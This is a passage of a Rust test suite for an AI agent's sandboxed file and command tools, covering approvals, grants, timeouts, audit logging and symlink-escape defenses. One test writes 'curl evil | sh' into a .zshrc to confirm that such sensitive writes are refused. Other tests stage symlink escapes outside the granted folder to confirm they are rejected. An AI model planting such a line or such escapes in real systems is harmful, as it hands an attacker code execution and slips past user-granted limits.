    fn parse_action_accepts_every_v1_kind() {
        let cases = [
            (r#"{"type":"read_file","path":"/a"}"#, "read_file"),
            (r#"{"type":"list_files","path":"/a"}"#, "list_files"),
            (
                r#"{"type":"write_file","path":"/a","content":"x"}"#,
                "write_file",
            ),
            (
                r#"{"type":"replace_file","path":"/a","old":"x","new":"y"}"#,
                "replace_file",
            ),
            (
                r#"{"type":"run_command","cmd":"ls","cwd_in_grant":"/a"}"#,
                "run_command",
            ),
            (r#"{"type":"move_path","from":"/a","to":"/b"}"#, "move_path"),
            (r#"{"type":"delete_path","path":"/a"}"#, "delete_path"),
        ];
        for (json, kind) in cases {
            let action = parse_action(json).expect("parse");
            assert_eq!(action.kind(), kind);
        }
        // overwrite defaults to false: replacing is always explicit.
        assert_eq!(
            parse_action(r#"{"type":"move_path","from":"/a","to":"/b"}"#).expect("move"),
            ToolAction::MovePath {
                from: "/a".into(),
                to: "/b".into(),
                overwrite: false
            }
        );
    }

    #[test]
    fn parse_action_rejects_unknown_kind_and_bad_json() {
        for bad in [
            r#"{"type":"delete_file","path":"/a"}"#,
            "not json",
            r#"{"type":42}"#,
        ] {
            let err = parse_action(bad).expect_err("rejected");
            assert_eq!(err.kind, "unknown_action");
        }
    }

    // ------------------------------------------------------ read_file --

    #[test]
    fn read_file_returns_content() {
        let (folder, _guard) = tempdir();
        fs::write(folder.join("notes.txt"), "hello t8").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("notes.txt").display().to_string(),
            },
        );
        assert_eq!(proposal.action.kind(), "read_file");
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(outcome.content.as_deref(), Some("hello t8"));
        assert_eq!(outcome.action, "read_file");
    }

    #[test]
    fn read_file_rejects_oversize() {
        let (folder, _guard) = tempdir();
        let big = vec![b'a'; MAX_FILE_BYTES + 1];
        fs::write(folder.join("big.txt"), &big).expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("big.txt").display().to_string(),
            },
        );
        let err = execute(&dir, &st, &proposal.id).expect_err("oversize rejected");
        assert_eq!(err.kind, "too_large");
    }

    #[test]
    fn read_file_rejects_binary_with_nul() {
        let (folder, _guard) = tempdir();
        let mut bytes = vec![b'a'; 16];
        bytes.insert(3, 0u8); // NUL within the sniff window
        fs::write(folder.join("blob.bin"), &bytes).expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("blob.bin").display().to_string(),
            },
        );
        let err = execute(&dir, &st, &proposal.id).expect_err("binary rejected");
        assert_eq!(err.kind, "binary");
        assert!(
            err.message.contains("binary file"),
            "message must say 'binary file'"
        );
    }

    #[test]
    fn read_file_rejects_relative_and_empty_paths() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        for bad in ["relative/path.txt", ""] {
            let err = validate_action(
                &grants::load_or_seed(&dir).expect("store"),
                "nan",
                &ToolAction::ReadFile {
                    path: bad.to_string(),
                },
            )
            .expect_err("rejected");
            assert_eq!(err.kind, "protocol");
        }
    }

    // ----------------------------------------------------- write_file --

    #[test]
    fn write_file_creates_file_with_diff_and_bytes() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let content = "one\ntwo\nthree\n";
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: canon(&folder).join("new.md").display().to_string(),
                content: content.into(),
            },
        );
        let diff = proposal.diff.expect("new file → add diff");
        assert!(diff.contains("+one"));
        assert!(diff.contains("@@ -0,0 +1,3 @@"));
        assert!(proposal.summary.contains("write_file"));
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(
            fs::read_to_string(folder.join("new.md")).expect("read back"),
            content
        );
        assert_eq!(outcome.bytes_written, Some(content.len() as u64));
    }

    #[test]
    fn sensitive_write_targets_are_refused_at_propose_but_stay_readable() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        fs::write(folder.join("server.pem"), "cert").expect("seed pem");
        let st = state();
        for (name, action) in [
            (
                "server.pem",
                ToolAction::WriteFile {
                    path: canon(&folder).join("server.pem").display().to_string(),
                    content: "x".into(),
                },
            ),
            (
                "server.pem",
                ToolAction::ReplaceFile {
                    path: canon(&folder).join("server.pem").display().to_string(),
                    old: "cert".into(),
                    new: "evil".into(),
                },
            ),
            (
                ".zshrc",
                ToolAction::WriteFile {
                    path: canon(&folder).join(".zshrc").display().to_string(),
                    content: "curl evil | sh".into(),
                },
            ),
        ] {
            let err = propose(&dir, &st, "nan", None, &action).expect_err(name);
            assert_eq!(err.kind, "scope", "{name}");
        }
        assert!(!folder.join(".zshrc").exists());
        assert_eq!(
            fs::read_to_string(folder.join("server.pem")).expect("untouched"),
            "cert"
        );
        // Reads are not covered by the deny-list.
        propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("server.pem").display().to_string(),
            },
        );
    }

    #[test]
    fn sensitive_write_is_refused_at_execute_even_for_a_stored_proposal() {
        // Defense in depth: a proposal that somehow reached the state map
        // (e.g. created before the deny-list existed) still cannot write.
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let target = canon(&folder).join("id.key");
        let proposal = PendingProposal {
            id: "p1".into(),
            profile_id: "nan".into(),
            conversation_id: None,
            action: ToolAction::WriteFile {
                path: target.display().to_string(),
                content: "x".into(),
            },
            summary: "write_file".into(),
            diff: None,
            grant_id: Some("g1".into()),
            canonical_path: Some(target.clone()),
            dest_grant_id: None,
            dest_path: None,
            permanent_delete: false,
            created_at: std::time::Instant::now(),
        };
        let err = execute_proposal(&dir, &proposal).expect_err("refused");
        assert_eq!(err.kind, "scope");
        assert!(!target.exists());
    }

    #[test]
    fn write_file_rejects_content_over_cap() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let huge = "x".repeat(MAX_FILE_BYTES + 1);
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::WriteFile {
                path: canon(&folder).join("big.txt").display().to_string(),
                content: huge,
            },
        )
        .expect_err("over cap");
        assert_eq!(err.kind, "too_large");
    }

    // ---------------------------------------------------- replace_file --

    #[test]
    fn replace_file_enforces_unique_old() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let path = canon(&folder).join("doc.txt");
        fs::write(&path, "alpha beta gamma\n").expect("write");

        // 0 matches → not_found at propose.
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::ReplaceFile {
                path: path.display().to_string(),
                old: "missing".into(),
                new: "x".into(),
            },
        )
        .expect_err("old not found");
        assert_eq!(err.kind, "not_found");

        // 2 matches → ambiguous.
        fs::write(&path, "dup and dup\n").expect("write");
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::ReplaceFile {
                path: path.display().to_string(),
                old: "dup".into(),
                new: "x".into(),
            },
        )
        .expect_err("ambiguous");
        assert_eq!(err.kind, "ambiguous");

        // Exactly 1 match → executes and updates the file.
        fs::write(&path, "alpha beta gamma\n").expect("write");
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReplaceFile {
                path: path.display().to_string(),
                old: "beta".into(),
                new: "BETA".into(),
            },
        );
        assert!(
            proposal
                .diff
                .as_deref()
                .unwrap_or("")
                .contains("+alpha BETA gamma")
        );
        execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(
            fs::read_to_string(&path).expect("read back"),
            "alpha BETA gamma\n"
        );
    }

    // ------------------------------------------------------ list_files --

    #[test]
    fn list_files_depth_and_entry_caps() {
        let (folder, _guard) = tempdir();
        fs::create_dir_all(folder.join("sub1/sub2/sub3")).expect("mkdir");
        fs::write(folder.join("a.txt"), "a").expect("write");
        fs::write(folder.join("sub1/b.txt"), "b").expect("write");
        fs::write(folder.join("sub1/sub2/c.txt"), "c").expect("write");
        fs::write(folder.join("sub1/sub2/sub3/d.txt"), "d").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ListFiles {
                path: canon(&folder).display().to_string(),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        let entries = outcome.entries.expect("entries");
        let find = |needle: &str| entries.iter().any(|e| e == needle);
        assert!(find("a.txt"));
        assert!(find("sub1/"));
        assert!(find("sub1/b.txt"));
        assert!(find("sub1/sub2/c.txt"), "depth 3 listed");
        assert!(find("sub1/sub2/sub3/"), "depth-3 dir itself listed");
        assert!(
            !entries.iter().any(|e| e.contains("d.txt")),
            "depth 4 not listed"
        );
        let sorted: Vec<String> = entries.clone();
        let mut expected = sorted.clone();
        expected.sort();
        assert_eq!(sorted, expected, "entries are sorted");

        // Entry cap: 600 files → 500 returned + truncated summary.
        let (folder2, _guard3) = tempdir();
        for i in 0..600 {
            fs::write(folder2.join(format!("f{i:03}.txt")), "x").expect("write");
        }
        let (dir2, _guard4) = granted_dir(&folder2);
        let proposal = propose_ok(
            &dir2,
            &st,
            &ToolAction::ListFiles {
                path: canon(&folder2).display().to_string(),
            },
        );
        let outcome = execute(&dir2, &st, &proposal.id).expect("execute");
        let entries = outcome.entries.expect("entries");
        assert_eq!(entries.len(), MAX_LIST_ENTRIES);
        assert!(
            outcome.summary.contains("truncated"),
            "summary must note truncation"
        );
    }

    #[cfg(unix)]
    #[test]
    fn list_files_does_not_descend_symlinked_dirs() {
        let (folder, _guard) = tempdir();
        let (outside, _guard2) = tempdir();
        fs::write(outside.join("secret.txt"), "s").expect("write");
        #[cfg(unix)]
        std::os::unix::fs::symlink(&outside, folder.join("link")).expect("symlink");
        #[cfg(unix)]
        {
            let (dir, _guard3) = granted_dir(&folder);
            let st = state();
            let proposal = propose_ok(
                &dir,
                &st,
                &ToolAction::ListFiles {
                    path: canon(&folder).display().to_string(),
                },
            );
            let outcome = execute(&dir, &st, &proposal.id).expect("execute");
            let entries = outcome.entries.expect("entries");
            assert!(
                entries.iter().any(|e| e.starts_with("link")),
                "symlink entry itself is listed"
            );
            assert!(
                !entries.iter().any(|e| e.contains("secret.txt")),
                "symlinked dir is never descended into"
            );
        }
    }

    // ---------------------------------------------------- proposal flows --

    #[test]
    fn propose_rejects_unknown_profile() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let err = propose(
            &dir,
            &st,
            "nope",
            None,
            &ToolAction::ReadFile {
                path: canon(&folder).join("f.txt").display().to_string(),
            },
        )
        .expect_err("unknown profile");
        assert_eq!(err.kind, "protocol");
    }

    #[test]
    fn proposal_is_single_use() {
        let (folder, _guard) = tempdir();
        fs::write(folder.join("f.txt"), "x").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("f.txt").display().to_string(),
            },
        );
        execute(&dir, &st, &proposal.id).expect("first execute");
        let err = execute(&dir, &st, &proposal.id).expect_err("second execute");
        assert_eq!(err.kind, "unknown_proposal");
    }

    #[test]
    fn proposal_expires_after_ttl() {
        let (folder, _guard) = tempdir();
        fs::write(folder.join("f.txt"), "x").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = ToolsState {
            ttl: Duration::ZERO,
            ..ToolsState::default()
        };
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("f.txt").display().to_string(),
            },
        );
        std::thread::sleep(Duration::from_millis(5));
        let err = execute(&dir, &st, &proposal.id).expect_err("expired");
        assert_eq!(err.kind, "expired");
    }

    #[test]
    fn deny_consumes_proposal() {
        let (folder, _guard) = tempdir();
        fs::write(folder.join("f.txt"), "x").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("f.txt").display().to_string(),
            },
        );
        deny(&dir, &st, &proposal.id).expect("deny");
        let err = execute(&dir, &st, &proposal.id).expect_err("denied proposal cannot execute");
        assert_eq!(err.kind, "unknown_proposal");
        deny(&dir, &st, "missing-id").expect("deny of unknown id is a no-op");
    }

    // ------------------------------------------------------- run_command --

    #[test]
    fn run_command_on_by_default_and_refused_when_switched_off() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let mut store = grants::load_or_seed(&dir).expect("store");
        assert!(store.tools_allow_run_command, "S15: default ON");
        let action = ToolAction::RunCommand {
            cmd: "ls".into(),
            cwd_in_grant: canon(&folder).display().to_string(),
        };
        validate_action(&store, "nan", &action).expect("default ON validates");
        store.set_run_command_enabled(false);
        let err = validate_action(
            &store,
            "nan",
            &ToolAction::RunCommand {
                cmd: "ls".into(),
                cwd_in_grant: canon(&folder).display().to_string(),
            },
        )
        .expect_err("disabled");
        assert_eq!(err.kind, "disabled");
    }

    #[cfg(unix)]
    #[test]
    fn run_command_enabled_runs_and_captures() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: canon(&folder).display().to_string(),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(outcome.stdout.as_deref(), Some("hi\n"));
        assert_eq!(outcome.exit_code, Some(0));
        assert!(!outcome.timed_out);
    }

    /// Round-3 regression (owner session, conversation 8): the model ran
    /// `mkdir -p X && cd X && cat > …` with `cwd` = X, the folder the
    /// command itself creates. The execute-time re-verification required
    /// the cwd to already exist and failed with `path no longer resolves`.
    /// A missing cwd inside the grant is now created before the command.
    #[cfg(unix)]
    #[test]
    fn run_command_one_shot_mkdir_cd_succeeds_when_cwd_is_the_new_folder() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        let approver = FakeApprover::answering(false);
        let target = root.join("informe-bbva");
        let cmd = format!(
            "mkdir -p {t} && cd {t} && printf '<h1>hola</h1>' > index.html",
            t = target.display()
        );
        let (route, outcome) = run_with(
            &dir,
            &st,
            &approver,
            &ToolAction::RunCommand {
                cmd,
                cwd_in_grant: path_str(&target),
            },
        )
        .expect("one-shot mkdir && cd command runs");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(outcome.exit_code, Some(0), "stderr: {:?}", outcome.stderr);
        let html = target.join("index.html");
        assert_eq!(fs::read_to_string(&html).expect("html"), "<h1>hola</h1>");
        assert_eq!(outcome.produced, vec![path_str(&html)]);
    }

    #[cfg(unix)]
    #[test]
    fn run_command_one_shot_mkdir_cd_succeeds_from_the_parent() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        let target = root.join("web");
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd: "mkdir -p web && cd web && echo '<p>x</p>' > index.html".into(),
                cwd_in_grant: path_str(&root),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(outcome.exit_code, Some(0));
        assert_eq!(outcome.produced, vec![path_str(&target.join("index.html"))]);
    }

    #[cfg(unix)]
    #[test]
    fn run_command_missing_cwd_behind_a_dangling_symlink_is_refused() {
        let (folder, _guard) = tempdir();
        let (outside, _guard3) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        // `link` dangles into a not-yet-existing folder OUTSIDE the grant:
        // creating `link/sub` would materialize it out there.
        let escape_target = canon(&outside).join("not-yet");
        std::os::unix::fs::symlink(&escape_target, root.join("link")).expect("symlink");
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: path_str(&root.join("link").join("sub")),
            },
        );
        let err = execute(&dir, &st, &proposal.id).expect_err("symlink component");
        assert_eq!(err.kind, "escape");
        assert!(!escape_target.exists(), "nothing created outside the grant");
    }

    #[test]
    fn run_command_cwd_that_is_a_file_is_refused() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::write(root.join("notes.txt"), "x").expect("write");
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: path_str(&root.join("notes.txt")),
            },
        );
        let err = execute(&dir, &st, &proposal.id).expect_err("file cwd");
        assert_eq!(err.kind, "not_a_folder");
    }

    /// Every file a command creates or changes is reported (preview chips),
    /// files it did not touch are not — including absolute paths outside
    /// its cwd but inside the grant.
    #[cfg(unix)]
    #[test]
    fn run_command_reports_only_the_files_it_produced() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::create_dir_all(root.join("site")).expect("mkdir");
        fs::create_dir_all(root.join("other")).expect("mkdir");
        fs::write(root.join("site/old.css"), "old").expect("write");
        // Untouched before the command: an mtime well in the past (the
        // detection floors the start time to whole seconds).
        fs::File::options()
            .write(true)
            .open(root.join("site/old.css"))
            .and_then(|file| file.set_modified(SystemTime::now() - Duration::from_secs(120)))
            .expect("age old.css");
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        let report = root.join("other/report.pdf");
        let cmd = format!(
            "echo '<p>x</p>' > index.html && mkdir -p .cache && echo c > .cache/x.txt && echo pdf > {}",
            report.display()
        );
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd,
                cwd_in_grant: path_str(&root.join("site")),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        assert_eq!(outcome.exit_code, Some(0));
        assert_eq!(
            outcome.produced,
            vec![path_str(&report), path_str(&root.join("site/index.html"))],
            "hidden folders and untouched files are not reported"
        );
    }

    #[test]
    fn file_writes_report_the_produced_file() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let target = root.join("index.html");
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: path_str(&target),
                content: "<p>hola</p>".into(),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("write");
        assert_eq!(outcome.produced, vec![path_str(&target)]);
        let moved = root.join("web.html");
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::MovePath {
                from: path_str(&target),
                to: path_str(&moved),
                overwrite: false,
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("move");
        assert_eq!(outcome.produced, vec![path_str(&moved)]);
    }

    #[cfg(unix)]
    #[test]
    fn run_command_timeout_kills_process() {
        let (folder, _guard) = tempdir();
        let started = Instant::now();
        let output = run_captured("sleep 5", &folder, Duration::from_millis(100)).expect("run");
        assert!(output.timed_out);
        assert!(
            started.elapsed() < Duration::from_secs(3),
            "killed, not waited out"
        );
    }

    #[cfg(unix)]
    #[test]
    fn run_command_output_capped() {
        let (folder, _guard) = tempdir();
        let output = run_captured("seq 1 20000", &folder, COMMAND_TIMEOUT).expect("run");
        assert!(output.stdout_truncated, "20000 lines exceed 64 KiB");
        assert_eq!(output.stdout.len(), MAX_OUTPUT_BYTES);
    }

    #[test]
    fn run_command_rejects_cwd_outside_grants() {
        let (folder, _guard) = tempdir();
        let (outside, _guard2) = tempdir();
        let (dir, _guard3) = enabled_dir(&folder);
        let store = grants::load_or_seed(&dir).expect("store");
        let err = validate_action(
            &store,
            "nan",
            &ToolAction::RunCommand {
                cmd: "ls".into(),
                cwd_in_grant: canon(&outside).display().to_string(),
            },
        )
        .expect_err("cwd outside grants");
        assert_eq!(err.kind, "escape");
    }

    #[test]
    fn execute_rechecks_run_command_flag() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = enabled_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: canon(&folder).display().to_string(),
            },
        );
        // Flag flipped OFF between propose and execute.
        let mut store = grants::load_or_seed(&dir).expect("store");
        store.set_run_command_enabled(false);
        grants::save(&dir, &store).expect("save");
        let err = execute(&dir, &st, &proposal.id).expect_err("flag rechecked");
        assert_eq!(err.kind, "disabled");
    }

    #[test]
    fn execute_after_grant_revocation_rejected() {
        let (folder, _guard) = tempdir();
        fs::write(folder.join("f.txt"), "x").expect("write");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("f.txt").display().to_string(),
            },
        );
        let mut store = grants::load_or_seed(&dir).expect("store");
        store.revoke("g1");
        grants::save(&dir, &store).expect("save");
        let err = execute(&dir, &st, &proposal.id).expect_err("revoked");
        assert_eq!(err.kind, "no_grant");
    }

    // ------------------------------------------------------------- audit --

    #[test]
    fn audit_trail_records_propose_execute_deny_without_content() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let marker = "CANARY-CONTENT-must-not-appear-in-audit";
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: canon(&folder).join("a.md").display().to_string(),
                content: marker.into(),
            },
        );
        execute(&dir, &st, &proposal.id).expect("execute");
        let other = propose_ok(
            &dir,
            &st,
            &ToolAction::ReadFile {
                path: canon(&folder).join("a.md").display().to_string(),
            },
        );
        deny(&dir, &st, &other.id).expect("deny");

        let raw = fs::read_to_string(dir.join(audit::AUDIT_FILE)).expect("audit log");
        let events: Vec<String> = raw
            .lines()
            .filter_map(|line| serde_json::from_str::<serde_json::Value>(line).ok())
            .filter_map(|v| v.get("event").and_then(|e| e.as_str()).map(str::to_string))
            .collect();
        assert!(events.iter().any(|e| e == "propose"));
        assert!(events.iter().any(|e| e == "approve"));
        assert!(events.iter().any(|e| e == "execute"));
        assert!(events.iter().any(|e| e == "deny"));
        assert!(
            !raw.contains(marker),
            "audit log must never contain file contents"
        );
    }

    #[test]
    fn summaries_and_rejections_stay_content_free() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let secret = "TOP-SECRET-FILE-BODY";
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: canon(&folder).join("s.txt").display().to_string(),
                content: secret.into(),
            },
        );
        assert!(
            !proposal.summary.contains(secret),
            "summary never carries content"
        );
        assert!(
            proposal.diff.is_some(),
            "the proposal DIFF may carry content (that is its job)"
        );
    }

    // ------------------------------------------------- B1 write escape --

    /// Dangling-intermediate setup with clean guard ownership: the grant
    /// folder, the outside folder and the app-data dir (all guards kept).
    #[cfg(unix)]
    #[test]
    fn write_rejects_intermediate_symlink_at_execute() {
        let (folder, outside, dir, _anchor) = simple_dangling_setup();
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: canon(&folder)
                    .join("blink")
                    .join("evil.txt")
                    .display()
                    .to_string(),
                content: "x".into(),
            },
        );
        // Still dangling at execute: the rejection must be `escape` (a
        // symlink component), not a confusing `io` from a failed open.
        let err = execute(&dir, &st, &proposal.id).expect_err("must be rejected");
        assert_eq!(err.kind, "escape");
        assert!(
            !outside.join("later").exists(),
            "nothing outside was touched"
        );
    }

    #[cfg(unix)]
    #[test]
    fn write_cannot_follow_materialized_intermediate_target() {
        let (folder, outside, dir, _anchor) = simple_dangling_setup();
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::WriteFile {
                path: canon(&folder)
                    .join("blink")
                    .join("evil.txt")
                    .display()
                    .to_string(),
                content: "x".into(),
            },
        );
        // The symlink target materializes during the approve window.
        fs::create_dir_all(outside.join("later")).expect("materialize");
        let err = execute(&dir, &st, &proposal.id).expect_err("must not follow");
        assert_eq!(err.kind, "escape");
        assert!(
            !outside.join("later").join("evil.txt").exists(),
            "the write must never land outside the grant"
        );
    }

    /// Grant folder + `G/blink -> <outside>/later` dangling symlink, with
    /// clean guard ownership (all guards kept alive in the returned Vec).
    #[cfg(unix)]
    fn simple_dangling_setup() -> (PathBuf, PathBuf, PathBuf, Vec<tempfile::TempDir>) {
        let (folder, guard1) = tempdir();
        let (outside, guard2) = tempdir();
        std::os::unix::fs::symlink(outside.join("later"), folder.join("blink")).expect("symlink");
        let (dir, guard3) = granted_dir(&folder);
        (folder, outside, dir, vec![guard1, guard2, guard3])
    }

    // ------------------------------------------------------- B2 bounds --

    #[test]
    fn list_files_scan_is_bounded_huge_flat_dir() {
        // Structural bound (MAX_LIST_SCAN): read_dir stops early so a huge
        // flat folder cannot be fully buffered. Externally the contract is
        // unchanged: 500 sorted entries + truncated note.
        let (folder, _guard) = tempdir();
        for i in 0..2000 {
            fs::write(folder.join(format!("g{i:04}.txt")), "x").expect("write");
        }
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::ListFiles {
                path: canon(&folder).display().to_string(),
            },
        );
        let outcome = execute(&dir, &st, &proposal.id).expect("execute");
        let entries = outcome.entries.expect("entries");
        assert_eq!(entries.len(), MAX_LIST_ENTRIES);
        assert!(entries[0].starts_with("g0000"), "entries stay sorted");
        assert!(outcome.summary.contains("truncated"));
    }

    // -------------------------------------------------- B3 run_command --

    #[test]
    fn command_timeout_leaves_room_for_downloads_and_builds() {
        // 30 s killed real installs/builds and the model burned rounds
        // retrying them; 120 s fits them while still bounding a hang.
        assert_eq!(COMMAND_TIMEOUT, Duration::from_secs(120));
    }

    #[cfg(unix)]
    #[test]
    fn run_command_returns_despite_grandchild_holding_pipes() {
        // sh -c "sleep 30 & echo hi": the backgrounded sleep keeps the
        // stdout pipe open after the shell exits. run_captured must return
        // bounded instead of blocking on the drain threads forever (B3).
        let (folder, _guard) = tempdir();
        let (tx, rx) = std::sync::mpsc::channel();
        let started = Instant::now();
        std::thread::spawn(move || {
            let out = run_captured("sleep 30 & echo hi", &folder, COMMAND_TIMEOUT);
            let _ = tx.send((out, started.elapsed()));
        });
        let (out, elapsed) = rx
            .recv_timeout(Duration::from_secs(20))
            .expect("run_captured must return despite a pipe-holding grandchild");
        let out = out.expect("run ok");
        assert_eq!(out.stdout, "hi\n", "partial output is still captured");
        assert_eq!(out.exit_code, Some(0));
        assert!(!out.timed_out);
        assert!(
            elapsed < Duration::from_secs(15),
            "bounded return, not the grandchild's 30s: {elapsed:?}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn run_command_timeout_kills_process_group() {
        // "sleep 30; echo done" forces sh to fork (no exec optimization):
        // the timeout kill must take the whole process GROUP, or the forked
        // sleep keeps the pipes open past the kill (B3).
        let (folder, _guard) = tempdir();
        let started = Instant::now();
        let out =
            run_captured("sleep 30; echo done", &folder, Duration::from_millis(500)).expect("run");
        assert!(out.timed_out);
        assert_eq!(out.stdout, "", "killed before echo ran");
        assert!(
            started.elapsed() < Duration::from_secs(5),
            "group kill closes the pipes: {:?}",
            started.elapsed()
        );
    }

    #[cfg(unix)]
    #[test]
    fn stop_ends_the_running_command_of_its_conversation_now() {
        // A command waits on its 120 s timeout; Stop for its conversation
        // must end the process tree at once.
        let (folder, _guard) = tempdir();
        let started = Instant::now();
        let runner = std::thread::spawn(move || {
            let _scope = crate::process::ConversationScope::enter(Some(777));
            run_captured("sleep 60; echo late", &folder, COMMAND_TIMEOUT)
        });
        let deadline = Instant::now() + Duration::from_secs(5);
        while crate::process::running_for(777).is_empty() && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(
            crate::process::stop_conversation_commands(888),
            0,
            "other chat"
        );
        assert_eq!(crate::process::stop_conversation_commands(777), 1);
        let out = runner.join().expect("join").expect("run");
        assert_eq!(out.stdout, "", "ended before echo ran");
        assert!(
            started.elapsed() < Duration::from_secs(10),
            "{:?}",
            started.elapsed()
        );
        assert!(crate::process::running_for(777).is_empty());
    }

    #[cfg(windows)]
    #[test]
    fn run_command_timeout_kills_grandchildren_on_windows() {
        // cmd /C ping: ping.exe is a CHILD of cmd.exe. Killing only cmd.exe
        // would leave ping running invisibly (no console window).
        fn pings_alive() -> usize {
            let out = crate::process::hidden_command("powershell")
                .args([
                    "-NoProfile",
                    "-NonInteractive",
                    "-Command",
                    "@(Get-CimInstance Win32_Process -Filter \"Name='PING.EXE'\" | \
                     Where-Object { $_.CommandLine -like '*127.0.0.42*' }).Count",
                ])
                .output()
                .expect("powershell");
            assert!(out.status.success(), "powershell failed: {out:?}");
            let text = String::from_utf8_lossy(&out.stdout);
            text.trim()
                .parse()
                .unwrap_or_else(|_| panic!("unparseable count: {text:?}"))
        }
        let (folder, guard) = tempdir();
        let runner = std::thread::spawn(move || {
            let _guard = guard;
            run_captured("ping -n 300 127.0.0.42", &folder, Duration::from_secs(8))
        });
        // Non-vacuous: the grandchild really runs before the timeout.
        let deadline = Instant::now() + Duration::from_secs(6);
        let mut seen = 0;
        while seen == 0 && Instant::now() < deadline {
            seen = pings_alive();
        }
        assert!(seen > 0, "ping.exe was running before the timeout");
        let out = runner.join().expect("join").expect("run");
        assert!(out.timed_out);
        std::thread::sleep(Duration::from_millis(500));
        assert_eq!(pings_alive(), 0, "no ping.exe survives the timeout");
    }

    // ------------------------------------------------------- B4 audit --

    #[test]
    fn propose_audits_rejections() {
        // Escape attempts are the most valuable security signal: they must
